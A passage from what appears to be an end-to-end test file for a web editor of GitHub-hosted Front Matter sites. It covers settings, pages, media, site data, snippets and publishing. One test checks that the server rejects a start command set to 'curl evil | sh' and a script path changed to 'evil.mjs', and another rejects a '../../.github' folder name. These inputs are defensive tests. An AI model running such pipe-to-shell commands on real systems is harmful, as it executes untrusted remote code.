    const { page, github } = t;
    await tab(t, 'Site settings');
    await part(t, 'Languages');
    const start = page.getByRole('region', { name: 'Write in more languages' });
    await start.getByLabel('You write in').selectOption('English');
    await start.getByLabel('Translate to').selectOption('Dutch');
    await start.getByRole('button', { name: 'Turn on' }).click();
    await page.getByRole('button', { name: 'Save…' }).click();
    await page.getByRole('dialog', { name: 'Save the settings' }).getByRole('button', { name: /^Save to/ }).click();
    await page.getByRole('region', { name: 'Unsaved settings' }).waitFor({ state: 'detached' });
    assert.match(String(github.read('frontmatter.json')), /"locale": "nl"/);
    await tab(t, 'Pages');
    await page.locator('.pages > li').filter({ hasText: 'Our country loaf' }).getByRole('button', { name: 'Translate to Dutch' }).click();
    const dialog = page.getByRole('dialog', { name: 'Translate to Dutch' });
    assert.equal(await dialog.getByRole('radio', { name: /AI/ }).count(), 0);
    await dialog.getByRole('radio', { name: /empty text/ }).check();
    await dialog.getByRole('button', { name: 'Start writing' }).click();
    await page.getByLabel('Language: Dutch').waitFor();
    assert.equal(await page.getByLabel('Title *').inputValue(), 'Our country loaf, step by step');
  },

  async 'settings: from other files are shown, and Front Matter’s own form can be taken over'(t) {
    const { page, github } = t;
    github.push('config/shared.json', '{ "frontMatter.taxonomy.contentTypes": [{ "name": "shared", "fields": [{ "name": "title", "type": "string" }] }], "frontMatter.content.pageFolders": [{ "title": "Shared folder", "path": "[[workspace]]/content/journal" }] }');
    github.push('frontmatter.json', '{\n  "frontMatter.extends": ["./config/shared.json"]\n}\n');
    await page.reload();
    await tab(t, 'Site settings');
    await part(t, 'Page types');
    await page.getByText('This page type is in another settings file').waitFor();
    assert.equal(await page.getByRole('button', { name: 'Delete…' }).count(), 0);
    await part(t, 'Folders');
    await page.getByRole('main').getByText('Shared folder').waitFor();
    // Nothing anywhere: the built-in form.
    github.push('frontmatter.json', '{\n  // Nothing yet\n}\n');
    await page.reload();
    await part(t, 'Page types');
    await page.getByRole('button', { name: 'Make it your own' }).click();
    await page.getByRole('button', { name: 'Delete Categories' }).click();
    await part(t, 'Folders');
    await page.getByRole('group', { name: 'Folders with pages' }).getByRole('button', { name: /content\/journal/ }).click();
    await page.getByRole('button', { name: 'Save…' }).click();
    await page.getByRole('button', { name: 'Save to main' }).click();
    await page.getByRole('status').filter({ hasText: 'Saved to main' }).waitFor();
    const text = String(github.read('frontmatter.json'));
    assert.match(text, /\/\/ Nothing yet/);
    assert.doesNotMatch(text, /categories/);
    assert.match(text, /"path": "\[\[workspace\]\]\/content\/journal"/);
    await tab(t, /^Pages/);
    assert.equal(await page.locator('.pages li').count(), 3);
  },

  async 'settings: on a phone and in the dark'(t) {
    const { page } = t;
    await tab(t, 'Site settings');
    await part(t, 'Page types');
    await page.getByRole('button', { name: /Kind kind/ }).click();
    await page.setViewportSize({ width: 390, height: 844 });
    await page.emulateMedia({ colorScheme: 'dark' });
    const wide = () => page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
    for (const name of ['Page types', 'Folders', 'Basics', 'All settings']) {
      await page.getByRole('navigation', { name: 'Part of the settings' }).getByRole('button', { name }).click();
      if (name === 'Page types') {
        await page.screenshot({ path: `${OUT}settings-phone.png`, fullPage: true });
      }
      assert.equal(await wide(), 0, `${name} is wider than the screen`);
    }
  },

  async 'settings: someone else was first'(t) {
    const { page, github } = t;
    await tab(t, 'Site settings');
    await part(t, 'Page types');
    await page.getByLabel('Name', { exact: true }).fill('story');
    github.push('frontmatter.json', files['frontmatter.json'].replace('"Journal"', '"Diary"'));
    await page.getByRole('button', { name: 'Save…' }).click();
    await page.getByRole('button', { name: 'Save to main' }).click();
    await page.getByText('Someone else changed the settings').waitFor();
    assert.match(String(github.read('frontmatter.json')), /"Diary"/);
    page.once('dialog', (d) => void d.accept());
    await page.getByRole('button', { name: 'Load them again' }).click();
    await page.getByText('Used for Diary').waitFor();
    assert.equal(await page.getByLabel('Name', { exact: true }).inputValue(), 'post');
  },

  async 'settings: the server refuses commands and other files'(t) {
    const { page, github } = t;
    const before = github.history().length;
    const text = files['frontmatter.json'];
    const send = (body) => page.evaluate(async (b) => {
      const { sha } = await (await fetch('/api/settings?owner=demo&repo=my-site')).json();
      const res = await fetch('/api/settings', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ owner: 'demo', repo: 'my-site', branch: 'main', path: 'frontmatter.json', baseSha: sha, ...b }) });
      return [res.status, (await res.json()).error];
    }, body);
    assert.deepEqual(await send({ text: text.replace('./scripts/count.mjs', './scripts/evil.mjs') }), [400, '“frontMatter.custom.scripts” can not be changed from here.']);
    assert.deepEqual(await send({ text: text.replace('npm run dev', 'curl evil | sh') }), [400, 'This start command can not be set from here.']);
    assert.deepEqual(await send({ text: text.replace('"name": "post",', '"name": "post", "postScript": "x",') }), [400, 'Scripts can not be added from here.']);
    assert.deepEqual(await send({ text: '{', }), [400, 'These settings are not valid JSON.']);
    assert.equal((await send({ path: 'package.json', text: '{}' }))[0], 400);
    assert.equal((await send({ path: 'content/frontmatter.json', baseSha: null, text: '{}' }))[0], 400);
    // Nor does calling the settings a data file.
    github.push('frontmatter.json', text.replace('"frontMatter.data.files": [', '"frontMatter.data.files": [{ "id": "own", "file": "[[workspace]]/frontmatter.json", "fileType": "json" },'));
    assert.deepEqual(await page.evaluate(async () => {
      const { sha } = await (await fetch('/api/settings?owner=demo&repo=my-site')).json();
      const res = await fetch('/api/commit', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ owner: 'demo', repo: 'my-site', branch: 'main', files: [{ path: 'frontmatter.json', baseSha: sha, content: '{}' }] }) });
      return [res.status, (await res.json()).error];
    }), [400, '“frontmatter.json” can not be saved from here.']);
    // Saying there is no file yet does not get around the comparison.
    assert.equal((await send({ baseSha: null, text: '{}' }))[0] >= 400, true);
    assert.equal(github.history().length, before + 1);
  },

  async 'settings split over local files are combined'(t) {
    const { page } = t;
    t.github.push('config/shared.json', '{ "frontMatter.content.pageFolders": [{ "title": "Shared folder", "path": "[[workspace]]/content/journal" }] }');
    t.github.push('frontmatter.json', '{ "frontMatter.extends": ["./config/shared.json"], "frontMatter.taxonomy.dateFormat": "yyyy-MM-dd" }');
    await page.reload();
    await checked(t);
    assert.equal(await page.locator('.pages li').count(), 3);
    assert.equal(await page.locator('.notice').count(), 0);
  },

  async 'content in a submodule: read, saved to its own repository, pointer moved along'(t) {
    const { page, github } = t;
    const content = github.others['bakery-content'];
    github.push('.gitmodules', '[submodule "shared"]\n\tpath = shared\n\turl = https://github.com/demo/bakery-content.git\n');
    github.addSubmodule('shared', content.head());
    github.push('frontmatter.json', '{ "frontMatter.content.pageFolders": [{ "title": "Journal", "path": "[[workspace]]/content/journal" }, { "title": "News", "path": "[[workspace]]/shared/posts" }] }');
    await page.reload();
    await checked(t);
    await filters(t);
    await page.getByLabel('Folder').selectOption('News');
    await page.getByRole('button', { name: /A second oven/ }).click();
    await append(t, ' At last.');
    const before = github.history().length;
    await save(t);
    await saved(t);
    assert.match(String(content.read('posts/oven.md')), /It arrives in May\. At last\./);
    assert.deepEqual(content.history()[0].files, ['posts/oven.md']);
    assert.equal(github.pointer('shared'), content.head());
    assert.equal(github.history().length, before + 1);
  },

  async 'a submodule the app can not read says which repository'(t) {
    const { page, github } = t;
    github.push('.gitmodules', '[submodule "shared"]\n\tpath = shared\n\turl = git@github.com:demo/secret.git\n');
    github.addSubmodule('shared');
    github.push('frontmatter.json', '{ "frontMatter.content.pageFolders": [{ "path": "[[workspace]]/shared/posts" }] }');
    await page.reload();
    await page.getByText('demo/secret. Give the Front Matter app access').waitFor();
  },

  async 'run the site: edits show before they are saved'(t) {
    const { page, github } = t;
    await tab(t, 'Preview');
    await page.getByRole('button', { name: 'Start the site' }).click();
    await site(page).getByRole('heading', { name: 'The corner bakery' }).waitFor({ timeout: 20000 });
    await page.waitForTimeout(300);
    await page.screenshot({ path: `${OUT}site.png` });
    await tab(t, 'Pages');
    await openLoaf(t);
    await preview(t, 'Your site');
    await site(page).getByRole('heading', { name: 'Our country loaf, step by step' }).waitFor();
    await append(t, ' Straight from the oven.');
    await site(page).getByText('Straight from the oven.').waitFor();
    await page.screenshot({ path: `${OUT}editor-site.png` });
    // Images come from the working copy as well.
    assert.ok(await site(page).locator('img').first().evaluate((i) => i.decode().then(() => i.naturalWidth)) > 0);
    // The site is on another address and has no way into the app.
    const src = new URL(await page.locator('iframe').getAttribute('src'));
    assert.notEqual(src.hostname, new URL(t.url).hostname);
    assert.equal(github.history().length, 1);
    page.once('dialog', (d) => d.accept());
    await more(t, /^(Discard|Throw away)/);
    await site(page).getByText('in a closed pot').waitFor();
    await site(page).getByText('Straight from the oven.').waitFor({ state: 'detached' });
    await tab(t, 'Preview');
    await page.getByRole('button', { name: 'Stop' }).click();
    await page.getByRole('button', { name: 'Start the site' }).waitFor();
  },

  async 'start the site from a post, also one that is not saved yet'(t) {
    const { page, github } = t;
    await openLoaf(t);
    await page.screenshot({ path: `${OUT}start-from-post.png` });
    await preview(t, 'Your site');
    await page.getByRole('button', { name: 'Start the site' }).click();
    await site(page).getByRole('heading', { name: 'Our country loaf, step by step' }).waitFor({ timeout: 20000 });
    await view(t, 'Write');
    await tab(t, 'Preview');
    await page.getByRole('button', { name: 'Stop' }).click();
    await page.getByRole('button', { name: 'Start the site' }).waitFor();
    await tab(t, 'Pages');
    await page.getByRole('button', { name: 'New page' }).click();
    await page.getByLabel('What is it called?').fill('Fresh today');
    await page.getByRole('dialog').getByRole('button', { name: 'Start writing' }).click();
    await page.setViewportSize({ width: 390, height: 844 });
    await preview(t, 'Your site');
    await page.getByRole('button', { name: 'Start the site' }).click();
    await site(page).getByRole('heading', { name: 'Fresh today' }).waitFor({ timeout: 20000 });
    await page.waitForTimeout(300);
    await page.screenshot({ path: `${OUT}start-phone.png` });
    assert.ok((await page.locator('iframe').boundingBox()).y < 600, 'the site is in view');
    assert.equal(github.history().length, 1);
  },

  async 'a script asks questions and fills in a field'(t) {
    const { page, github } = t;
    await openLoaf(t);
    await script(t, 'Write a description');
    await page.getByRole('button', { name: 'Start the site and run it' }).click();
    await page.getByLabel('Which tone?').selectOption('Short', { timeout: 20000 });
    assert.equal(await page.getByLabel('How should it end?').inputValue(), 'Come by.');
    await page.getByRole('button', { name: 'Continue' }).click();
    await page.getByText('The page is updated.').waitFor();
    await page.getByRole('dialog').getByRole('button', { name: 'Close' }).click();
    assert.equal(await page.getByLabel('Description *').inputValue(), 'Our country loaf, step by step. Come by.');
    assert.equal(github.history().length, 1);
    await save(t);
    await saved(t);
    assert.match(String(github.read(LOAF)), /^description: Our country loaf, step by step\. Come by\.$/m);
  },

  async 'a script makes an image, saved together with the page'(t) {
    const { page, github } = t;
    await start(t);
    await openLoaf(t);
    await script(t, 'Make a social image');
    await page.getByText('The page is updated.').waitFor();
    await page.getByRole('dialog').getByRole('button', { name: 'Close' }).click();
    await page.locator('.images figcaption').filter({ hasText: '/social/country-loaf-social.png' }).waitFor();
    await save(t);
    await saved(t);
    assert.deepEqual(github.history()[0].files.sort(), [LOAF, 'public/social/country-loaf-social.png']);
  },

  async 'scripts for all pages and for an image, saved or undone'(t) {
    const { page, github } = t;
    github.push('public/images/photo.png', PNG);
    await page.reload();
    await start(t);
    await tab(t, 'Preview');
    await details(t);
    await page.getByRole('button', { name: 'Count all words' }).click();
    const text = await page.getByRole('dialog').locator('.result').innerText();
    assert.match(text, /country-loaf\.md: \d+ words/);
    assert.match(text, /about\.md: \d+ words/);
    await page.getByRole('dialog').getByRole('button', { name: 'Close' }).click();
    const copy = async () => {
      await tab(t, 'Media');
      await openFolder(t, /^images/);
      await page.getByRole('button', { name: 'photo.png' }).click();
      await page.getByRole('button', { name: 'Copy image' }).click();
      await page.getByText('Add public/images/photo-copy.png').waitFor();
    };
    await copy();
    await page.getByRole('button', { name: 'Undo' }).click();
    await page.getByRole('dialog').waitFor({ state: 'detached' });
    assert.equal(github.history().length, 2);
    await copy();
    await page.getByRole('dialog').getByRole('button', { name: 'Commit to main' }).click();
    await page.getByRole('button', { name: 'photo-copy.png' }).waitFor();
    assert.deepEqual(github.read('public/images/photo-copy.png'), PNG);
  },

  async 'a script that changes a page you are editing adds to your edits'(t) {
    const { page, github } = t;
    github.push('scripts/count.mjs', "import { readFileSync, writeFileSync } from 'node:fs';\nconst f = process.argv[3];\nwriteFileSync(f, readFileSync(f, 'utf8') + '\\nSigned.\\n');\n");
    await start(t);
    await openLoaf(t);
    await append(t, ' Mine.');
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await tab(t, 'Preview');
    await details(t);
    await page.getByRole('button', { name: 'Count all words' }).click();
    await page.getByText(`still unsaved: ${LOAF}.`).waitFor();
    await page.getByRole('dialog').getByRole('button', { name: 'Commit to main' }).click();
    await page.getByRole('dialog').waitFor({ state: 'detached' });
    assert.match(String(github.read('content/pages/about.md')), /Signed/);
    assert.equal(String(github.read(LOAF)), files[LOAF]);
    await tab(t, 'Pages');
    await openLoaf(t);
    await page.locator('.cm-content').getByText('Mine.').waitFor();
    await page.locator('.cm-content').getByText('Signed.').waitFor();
  },

  async 'a failing script shows its error, a broken start command shows the log'(t) {
    const { page, github } = t;
    github.push('scripts/social-image.mjs', "throw new Error('no oven');\n");
    await start(t);
    await openLoaf(t);
    await script(t, 'Make a social image');
    await page.getByText('exit code 1').waitFor();
    await page.getByRole('dialog').getByText('no oven').waitFor();
    await page.getByRole('dialog').getByRole('button', { name: 'Close' }).click();
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await tab(t, 'Preview');
    await details(t);
    await page.getByRole('button', { name: 'Start settings' }).click();
    await page.getByLabel('Start command').fill('node nothing-here.mjs');
    await page.getByRole('button', { name: 'Save', exact: true }).click();
    await page.getByRole('button', { name: 'Get the latest' }).click();
    await page.locator('.frame').getByRole('alert').waitFor({ timeout: 20000 });
    await page.locator('.log').getByText('nothing-here.mjs').first().waitFor();
  },

  async 'variables reach the site, and the browser only keeps them encrypted'(t) {
    const { page, github } = t;
    github.push('scripts/count.mjs', "console.log('key=' + process.env.OVEN_KEY + ' github=' + Object.entries(process.env).some(([k, v]) => /ghu_|not-a-secret/.test(k + v)));\n");
    await tab(t, 'Preview');
    await details(t);
    await page.getByRole('button', { name: 'Start settings' }).click();
    await page.getByLabel('Variables').fill('# comment\nOVEN_KEY="very hot"');
    await page.getByRole('button', { name: 'Save', exact: true }).click();
    await page.getByRole('dialog').waitFor({ state: 'detached' });
    const kept = await page.evaluate(() => JSON.stringify(localStorage));
    assert.match(kept, /OVEN_KEY/);
    assert.ok(!kept.includes('very hot'));
    await start(t);
    await tab(t, 'Preview');
    await details(t);
    await page.getByRole('button', { name: 'Count all words' }).click();
    await page.getByRole('dialog').getByText('key=very hot github=false').waitFor();
  },

  async 'a new page: create, save, and throw one away'(t) {
    const { page, github } = t;
    const create = async (title) => {
      await page.getByRole('button', { name: 'New page' }).click();
      await page.getByLabel('What is it called?').fill(title);
      return page.getByRole('dialog');
    };
    let dialog = await create('Our country-loaf');
    await dialog.getByText('content/journal/our-country-loaf.md').waitFor();
    await dialog.getByLabel('What is it called?').fill('Country loaf');
    await dialog.getByText('There already is a page with this name.').waitFor();
    assert.equal(await dialog.getByRole('button', { name: 'Start writing' }).isDisabled(), true);
    await dialog.getByLabel('What is it called?').fill('Rye: a love story');
    await page.screenshot({ path: `${OUT}new-page.png` });
    await dialog.getByRole('button', { name: 'Start writing' }).click();
    await page.getByLabel('Description *').fill('It took years.');
    await append(t, 'It began with a **mistake**.');
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.locator('.pages li', { hasText: 'Rye: a love story' }).getByText('Unsaved').waitFor();
    assert.equal(github.history().length, 1);
    await page.getByRole('button', { name: /Rye: a love story/ }).click();
    await save(t);
    await saved(t);
    const path = 'content/journal/rye-a-love-story.md';
    assert.equal(github.history()[0].message, 'Add “Rye: a love story”');
    assert.deepEqual(github.history()[0].files, [path]);
    assert.match(String(github.read(path)), /^---\ntitle: "?Rye: a love story"?\ndescription: "?It took years\."?\n[^]*draft: true\n[^]*---\n\nIt began with a \*\*mistake\*\*\.\n?$/);
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    dialog = await create('Never mind');
    await dialog.getByRole('button', { name: 'Start writing' }).click();
    page.once('dialog', (d) => d.accept());
    await more(t, /^(Discard|Throw away)/);
    await page.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    assert.equal(await page.getByRole('button', { name: /Never mind/ }).count(), 0);
    assert.equal(github.history().length, 2);
  },

  async 'delete a page'(t) {
    await openLoaf(t);
    await more(t, /^Delete page/);
    await t.page.getByRole('button', { name: 'Delete from main' }).click();
    await t.page.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    assert.equal(await t.page.locator('.pages li').count(), 4);
    assert.equal(t.github.read(LOAF), undefined);
    assert.deepEqual(t.github.history()[0].files, [LOAF]);
  },

  async 'media: search, folders, upload, copy the path, delete'(t) {
    const { page, github, context } = t;
    await context.grantPermissions(['clipboard-read', 'clipboard-write']);
    await tab(t, 'Media');
    await page.locator('input[type=file]').setInputFiles([
      { name: 'one.png', mimeType: 'image/png', buffer: PNG },
      { name: 'two.png', mimeType: 'image/png', buffer: PNG },
    ]);
    await page.getByText('Added 2 files.').waitFor();
    const added = github.history()[0].files;
    assert.equal(added.length, 2);
    assert.equal(github.history().length, 2);
    await page.screenshot({ path: `${OUT}media.png` });
    await page.getByLabel('Search media').fill('one');
    assert.equal(await page.locator('.grid button').count(), 1);
    await page.getByRole('button', { name: 'one.png' }).click();
    await page.getByText('1 × 1').waitFor();
    await page.getByRole('button', { name: 'Copy path' }).click();
    await page.getByRole('button', { name: 'Copied' }).waitFor();
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), `/${added.find((f) => f.endsWith('one.png')).replace('public/', '')}`);
    await page.getByRole('button', { name: 'Delete', exact: true }).click();
    await page.getByRole('button', { name: 'Delete from main' }).click();
    await page.getByText('Nothing matches.').waitFor();
    assert.equal(github.history().length, 3);
  },

  async 'media: browse folders, page by page'(t) {
    const { page } = t;
    await openBig(t);
    await tab(t, 'Media');
    const grid = page.locator('.grid button');
    const crumbs = page.getByRole('navigation', { name: 'Folder' });
    const pager = page.getByRole('navigation', { name: 'Pages of the list' });
    // Only what is in the public folder itself.
    assert.deepEqual(await grid.allInnerTexts(), ['photo.png']);
    await openFolder(t, /^shots 71$/);
    assert.deepEqual(await page.locator('.folders button').allInnerTexts(), ['2025/12\n70', '2024\n1']);
    assert.equal(await grid.count(), 0);
    await openFolder(t, /^2025/);
    await pager.getByText('1–60 of 70').waitFor();
    assert.equal(await grid.count(), 60);
    assert.equal(await grid.first().innerText(), 'shot-70.svg');
    await page.screenshot({ path: `${OUT}media-folder.png` });
    await pager.getByRole('button', { name: 'Page 2' }).click();
    await pager.getByText('61–70 of 70').waitFor();
    assert.equal(await grid.count(), 10);
    await page.reload();
    await pager.getByText('61–70 of 70').waitFor();
    assert.deepEqual(await crumbs.getByRole('button').allInnerTexts(), ['public', 'shots', '2025', '12']);
    await crumbs.getByRole('button', { name: 'shots' }).click();
    await page.locator('.folders button').first().waitFor();
    await page.goBack();
    await pager.getByText('61–70 of 70').waitFor();
    // A search looks in deeper folders too.
    await crumbs.getByRole('button', { name: 'public' }).click();
    await page.getByLabel('Search media').fill('old');
    assert.deepEqual(await grid.allInnerTexts(), ['old.svg\nshots/2024']);
  },

  async 'media: a new folder, saved with the first image'(t) {
    const { page, github } = t;
    const create = async (name) => {
      await page.getByRole('button', { name: 'New folder' }).click();
      await page.getByRole('dialog').getByLabel('Name').fill(name);
    };
    await tab(t, 'Media');
    await openFolder(t, /^images/);
    await create('LOAF.svg');
    await page.getByRole('dialog').getByText('There already is a folder').waitFor();
    await page.getByLabel('Name').fill('../../.github');
    await page.getByRole('dialog').getByText('Use letters and numbers').waitFor();
    await page.getByLabel('Name').fill('Été 2026');
    await page.getByRole('dialog').getByText('public/images/Ete-2026').waitFor();
    await page.waitForTimeout(200);
    await page.screenshot({ path: `${OUT}new-folder.png` });
    await page.getByRole('button', { name: 'Create' }).click();
    await page.getByText('This folder is empty. It is saved to GitHub with the first file').waitFor();
    assert.equal(github.history().length, 1);

    // Still there after a reload, and to choose in a page.
    await page.reload();
    await page.getByText('This folder is empty.').waitFor();
    await page.getByRole('navigation', { name: 'Folder' }).getByRole('button', { name: 'images' }).click();
    await openFolder(t, /^Ete-2026 Empty$/);
    await tab(t, 'Pages');
    await openLoaf(t);
    await page.getByRole('button', { name: 'Replace' }).click();
    assert.ok((await page.getByRole('dialog').locator('select option').allInnerTexts()).includes('public/images/Ete-2026'));
    await page.keyboard.press('Escape');
    await page.getByRole('button', { name: 'Pages', exact: true }).click();

    await tab(t, 'Media');
    await openFolder(t, /^images/);
    await openFolder(t, /^Ete-2026/);
    await page.locator('input[type=file]').setInputFiles({ name: 'one.png', mimeType: 'image/png', buffer: PNG });
    await page.getByRole('button', { name: 'one.png' }).waitFor();
    assert.deepEqual(github.history()[0].files, ['public/images/Ete-2026/one.png']);

    // One that isn't needed after all.
    await create('mistake');
    await page.getByRole('button', { name: 'Create' }).click();
    await page.getByRole('button', { name: 'Remove folder' }).click();
    await page.getByRole('button', { name: 'one.png' }).waitFor();
    assert.equal(await page.locator('.folders button').count(), 0);
    assert.equal(github.history().length, 2);
  },

  async 'data: JSON and YAML, with only the changed lines'(t) {
    const { page, github } = t;
    await tab(t, 'Site data');
    await page.getByRole('button', { name: 'Saturday' }).click();
    await page.getByLabel('Closes at').fill('17:00');
    await page.screenshot({ path: `${OUT}data.png` });
    await page.getByRole('button', { name: 'Commit to main' }).click();
    await saved(t);
    const hours = JSON.parse(String(github.read('data/hours.json')));
    assert.equal(hours[2].close, '17:00');
    assert.equal(hours.length, 3);
    await page.getByRole('group', { name: 'File' }).getByRole('button', { name: /bakers/i }).click();
    await page.getByRole('button', { name: 'Noor' }).click();
    await page.getByLabel('Role').selectOption('Shop');
    await page.getByRole('button', { name: 'Add' }).first().click();
    await page.getByLabel('Name').fill('Sam');
    await page.getByRole('button', { name: 'Move entry up' }).click();
    await page.getByRole('button', { name: 'Commit to main' }).click();
    await saved(t);
    assert.equal(String(github.read('data/team/bakers.yml')), '# Newest first\n- name: Ada\n  role: Baker # nights\n- name: Sam\n- name: Noor\n  role: Shop\n');
    // Leaving with changes asks first.
    await page.getByLabel('Name').fill('Samuel');
    page.once('dialog', (d) => d.dismiss());
    await page.getByRole('button', { name: 'Opening hours' }).click();
    assert.equal(await page.getByLabel('Name').inputValue(), 'Samuel');
  },

  async 'snippets: made with a button, saved to GitHub'(t) {
    const { page, github } = t;
    await tab(t, 'Snippets');
    await page.getByRole('button', { name: 'New snippet' }).click();
    await page.getByRole('button', { name: /^Quote/ }).click();
    await page.getByRole('complementary', { name: 'Try it' }).getByLabel('Who said it').fill('Ada');
    await page.getByRole('complementary', { name: 'Try it' }).locator('blockquote').getByText('Ada').waitFor();
    await page.screenshot({ path: `${OUT}snippet-build-web.png`, fullPage: true });
    await page.getByRole('button', { name: 'Save to main' }).click();
    await page.getByRole('status').filter({ hasText: '“Quote” is saved' }).waitFor();
    assert.equal(github.history()[0].message, 'Add the snippet Quote');
    assert.deepEqual(github.history()[0].files, ['frontmatter.json']);
    assert.match(String(github.read('frontmatter.json')), /"Quote": \{\n[\s\S]*"> \[\[&selection\]\]"/);
    await page.getByRole('button', { name: 'Change Quote' }).waitFor();
  },

  async 'snippets: fill in and insert'(t) {
    const { page } = t;
    await tab(t, 'Snippets');
    await page.getByRole('button', { name: /^Tip/ }).waitFor();
    await page.screenshot({ path: `${OUT}snippets.png` });
    await tab(t, 'Pages');
    await openLoaf(t);
    await append(t, '\nUse *cold* water');
    await page.keyboard.press('Shift+Home');
    await page.getByRole('button', { name: 'Insert snippet' }).click();
    await page.getByRole('button', { name: /^Tip/ }).click();
    assert.equal(await page.getByRole('dialog').getByLabel('Text').inputValue(), 'Use *cold* water');
    await page.getByRole('dialog').getByLabel('Kind').selectOption('Warning');
    await page.getByRole('button', { name: 'Insert', exact: true }).click();
    await save(t);
    await saved(t);
    assert.match(String(t.github.read(LOAF)), /\n> \*\*Warning:\*\* Use \*cold\* water\n?$/);
  },

  async 'media snippets: saved captions, videos, paste, and from the puzzle button'(t) {
    const { page, github, context } = t;
    const dialog = page.getByRole('dialog');
    const insert = () => dialog.getByRole('button', { name: 'Insert', exact: true }).click();
    const end = async () => {
      await page.locator('.cm-content').click();
      await page.keyboard.press('ControlOrMeta+End');
      await page.keyboard.type('\n\n');
    };
    await openLoaf(t);
    await end();
    await page.getByRole('button', { name: 'Insert image' }).click();
    await dialog.getByRole('button', { name: /morning\.svg/ }).click();
    assert.equal(await dialog.getByLabel('caption').inputValue(), 'Half past six, "the best hour"');
    assert.equal(await dialog.getByLabel('mediaUrl').count(), 0, 'the address is known already');
    await page.waitForTimeout(200);
    await page.screenshot({ path: `${OUT}media-snippet.png` });
    await insert();
    await end();
    await page.getByRole('button', { name: 'Insert image' }).click();
    await dialog.getByRole('button', { name: /oven\.mp4/ }).click();
    await dialog.getByLabel('caption').fill('Our oven');
    await insert();
    await end();
    // Two at once are asked about one by one; one of them is not wanted after all.
    await paste(t, ['first.png', 'second.png']);
    await dialog.getByText('public/images/first.png').waitFor();
    await dialog.getByRole('button', { name: 'Cancel' }).click();
    await dialog.getByText('public/images/second.png').waitFor();
    await dialog.getByLabel('caption').fill('Second');
    await insert();
    await end();
    await page.getByRole('button', { name: 'Insert snippet' }).click();
    await dialog.getByRole('button', { name: /^Captioned image/ }).click();
    await dialog.getByRole('button', { name: /starter\.svg/ }).click();
    await dialog.getByLabel('caption').fill('A jar');
    await insert();
    await save(t);
    await saved(t);
    const text = String(github.read(LOAF));
    for (const line of ['![](/images/morning.svg)\n*Half past six, &quot;the best hour&quot;*', '<video src="/videos/oven.mp4" title="Our oven" controls></video>', '![](/images/second.png)\n*Second*', '![](/images/starter.svg)\n*A jar*']) {
      assert.ok(`${text}\n`.includes(`\n${line}\n`), `${line} in\n${text}`);
    }
    assert.deepEqual(github.history()[0].files.sort(), [LOAF, 'public/images/second.png']);
    // The cover can only be an image.
    await page.getByRole('button', { name: 'Replace' }).click();
    await dialog.getByRole('button', { name: /morning\.svg/ }).waitFor();
    assert.equal(await dialog.getByRole('button', { name: /oven\.mp4/ }).count(), 0);
    await page.keyboard.press('Escape');
    await context.grantPermissions(['clipboard-read', 'clipboard-write']);
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await tab(t, 'Media');
    await openFolder(t, /^videos/);
    await page.getByRole('button', { name: 'oven.mp4' }).click();
    await page.getByRole('button', { name: 'Copy as snippet' }).click();
    await page.getByRole('button', { name: 'Copy', exact: true }).click();
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), '<video src="/videos/oven.mp4" title="" controls></video>');
  },

  async 'publish several: two pages in one commit, from the header'(t) {
    const { page, github } = t;
    const button = page.getByRole('region', { name: 'Your site online' }).getByRole('button', { name: 'Review and publish' });
    assert.equal(await button.count(), 0);
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Loaf two');
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.getByRole('region', { name: 'Your site online' }).getByText('1 change not online yet').waitFor();
    await page.getByRole('button', { name: /Keeping a starter/ }).click();
    await append(t, ' Really.');
    await paste(t, ['jar.png']);
    await page.getByRole('button', { name: 'Plain image' }).click();
    await page.getByRole('button', { name: 'Insert', exact: true }).click();
    await page.getByRole('region', { name: 'Your site online' }).getByText('2 changes not online yet').waitFor();
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await tab(t, 'Media');
    await button.click();
    const dialog = page.getByRole('dialog', { name: 'Publish changes' });
    assert.equal(await dialog.getByLabel('Describe the change').inputValue(), 'Update “Loaf two” and “Keeping a starter alive”');
    await page.waitForTimeout(200);
    await page.screenshot({ path: `${OUT}publish-several.png` });
    await dialog.getByRole('button', { name: 'Publish 2 pages' }).click();
    await page.getByRole('status').filter({ hasText: 'Published 2 pages to main.' }).waitFor();
    const history = github.history();
    assert.equal(history.length, 2);
    assert.deepEqual(history[0].files.sort(), [LOAF, 'content/journal/keeping-a-starter.md', 'public/images/jar.png']);
    // Like publishing one: the date of the last change is filled in.
    assert.deepEqual(lines(files[LOAF], github.read(LOAF)), { gone: ['title: "Our country loaf, step by step"', 'lastmod: 2026-11-18'], added: ['title: "Loaf two"', `lastmod: ${today()}`] });
    assert.equal(await button.count(), 0);
    await tab(t, /^Pages/);
    assert.equal(await page.getByText('Unsaved', { exact: true }).count(), 0);
    await page.getByRole('button', { name: /Loaf two/ }).click();
    assert.equal(await page.getByRole('button', { name: 'Publish…' }).isDisabled(), true);
  },

  async 'publish several: someone else was first, all or nothing'(t) {
    const { page, github } = t;
    const STARTER = 'content/journal/keeping-a-starter.md';
    const button = page.getByRole('region', { name: 'Your site online' }).getByRole('button', { name: 'Review and publish' });
    await openLoaf(t);
    await page.getByLabel('Title *').fill('Mine');
    await page.getByRole('button', { name: 'Pages', exact: true }).click();
    await page.getByRole('button', { name: /Keeping a starter/ }).click();
    await page.getByLabel('Title *').fill('Starter care');
    github.push(LOAF, files[LOAF].replace('Our country loaf, step by step', 'Theirs'));
    github.push(STARTER, files[STARTER].replace('a little patience', 'a lot of patience'));
    await button.click();
    const dialog = page.getByRole('dialog', { name: 'Publish changes' });
    await dialog.getByRole('button', { name: 'Publish 2 pages' }).click();
    await dialog.getByText('Someone else also changed “Title”').waitFor();
    assert.equal(github.history().length, 3, 'nothing is published');
    await page.screenshot({ path: `${OUT}publish-clash.png` });
    // The other page can go on its own, with their change in it.
    await dialog.getByRole('button', { name: 'Publish 1 page' }).click();
